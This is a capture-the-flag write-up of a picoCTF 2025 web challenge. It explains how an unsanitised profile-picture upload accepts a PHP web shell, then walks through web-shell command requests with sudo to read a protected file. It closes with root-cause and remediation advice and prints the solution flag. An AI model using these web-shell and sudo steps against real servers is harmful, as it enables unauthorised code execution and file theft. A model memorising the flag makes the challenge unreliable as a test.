# n0s4n1ty 1

| **Challenge** | n0s4n1ty 1 |
|--------------|------------|
| **Event** | picoCTF 2025 |
| **Category** | Web Exploitation |
| **Difficulty** | Easy |
| **Author** | Prince Niyonshuti N. |

---

# Challenge Description

> A developer has added profile picture upload functionality to a website. However, the implementation is flawed, and it presents an opportunity for you. Your mission, should you choose to accept it, is to navigate to the provided web page and locate the file upload area. Your ultimate goal is to find the hidden flag located in the `/root` directory.

## Hint

> File upload was not sanitized.

> Whenever you get a shell on a remote machine, check `sudo -l`.

---

# Initial Analysis

The application provides a profile picture upload functionality.

The challenge immediately suggests investigating the file upload mechanism, especially because the uploaded files are not properly sanitized or restricted.

The main questions are:

- Are only image files accepted?
- Is the file extension validated?
- Is the uploaded file stored in a web-accessible directory?
- Can the server execute uploaded server-side code?

---

# File Upload Vulnerability

The upload functionality does not properly validate the uploaded file.

Instead of restricting uploads to legitimate image formats, a PHP file can be uploaded successfully.

A PHP web shell was uploaded:

```text
shell.php
```

The application confirms the upload:

```text
The file shell.php has been uploaded
Path: uploads/shell.php
```

This reveals that the uploaded file is stored inside a web-accessible directory:

```text
/uploads/shell.php
```

Because the server processes PHP files, the uploaded file can be executed remotely.

This turns the file upload vulnerability into **Remote Code Execution (RCE)**.

---

# Exploitation

After uploading the PHP shell, the file was accessed through the following URL:

```text
http://standard-pizzas.picoctf.net:56001/uploads/shell.php?cmd=ls
```

The `cmd` parameter allows commands to be executed on the remote server.

Conceptually, the request follows this flow:

```text
HTTP Request
     │
     ▼
shell.php?cmd=<command>
     │
     ▼
PHP executes the command
     │
     ▼
Command output returned
```

This provides command execution on the target system.

---

# Privilege Investigation

The challenge hint suggests checking the current user's sudo permissions.

The following command was executed through the web shell:

```text
sudo -l
```

This allows us to determine whether the current user can execute commands with elevated privileges.

The goal is to identify whether privileged commands can be executed without requiring a password.

---

# Flag Retrieval

The target file was then read using:

```text
sudo cat /challenge/metadata.json
```

The request was sent through the web shell:

```text
http://standard-pizzas.picoctf.net:56001/uploads/shell.php?cmd=%20sudo%20cat%20/challenge/metadata.json
```

The server returned:

```json
{
  "flag": "picoCTF{wh47_c4n_u_d0_wPHP_7189176f}"
}
```

---

# Vulnerability Analysis

The challenge demonstrates an **Unrestricted File Upload** vulnerability.

The application fails to properly validate uploaded files before storing them.

A secure profile picture upload should only accept valid image files. However, the application allows a PHP script to be uploaded and subsequently executed by the web server.

The complete attack chain is:

```text
Unrestricted File Upload
          │
          ▼
Upload malicious PHP file
          │
          ▼
Access uploaded file
          │
          ▼
Remote Command Execution
          │
          ▼
Check sudo permissions
          │
          ▼
Execute privileged command
          │
          ▼
Read protected file
          │
          ▼
Retrieve flag
```

---

# Root Cause

The vulnerability is caused by insufficient validation of uploaded files.

A secure implementation should validate:

- File extension
- MIME type
- File content
- File signature (magic bytes)
- Storage location
- Server-side execution permissions

Simply checking the filename extension is not sufficient.

For example, an attacker may upload:

```text
shell.php
```

If the file is stored in a directory where the web server executes PHP code, the upload functionality effectively becomes a remote code execution primitive.

---

# Security Impact

An attacker exploiting this vulnerability could:

- upload arbitrary server-side code;
- execute commands on the server;
- access sensitive files;
- potentially escalate privileges;
- compromise the entire application or underlying host.

The severity depends on the privileges of the web server user and the permissions available through `sudo`.

---

# Remediation

To securely implement file uploads:

- Allow only required file types.
- Validate the actual file content, not only its extension.
- Verify MIME types server-side.
- Check file signatures (magic bytes).
- Rename uploaded files using randomly generated names.
- Store uploaded files outside the web root whenever possible.
- Disable script execution in upload directories.
- Apply least-privilege permissions to the web server user.
- Carefully review and restrict `sudo` permissions.
- Never allow uploaded user-controlled files to be executed as server-side code.

A secure architecture should ensure that an uploaded file is treated strictly as data, never as executable code.

---

# Flag

```text
picoCTF{wh47_c4n_u_d0_wPHP_7189176f}
```

---

# Lessons Learned

This challenge demonstrates how a seemingly simple profile picture upload feature can become a critical security vulnerability when file validation is improperly implemented.

The exploitation chain is particularly important:

> **Unrestricted File Upload → Remote Code Execution → Privilege Abuse → Sensitive File Disclosure**

The main lesson is that file uploads must be treated as untrusted input. Uploaded files should never be allowed to execute as server-side code, especially when they are stored in a web-accessible directory.
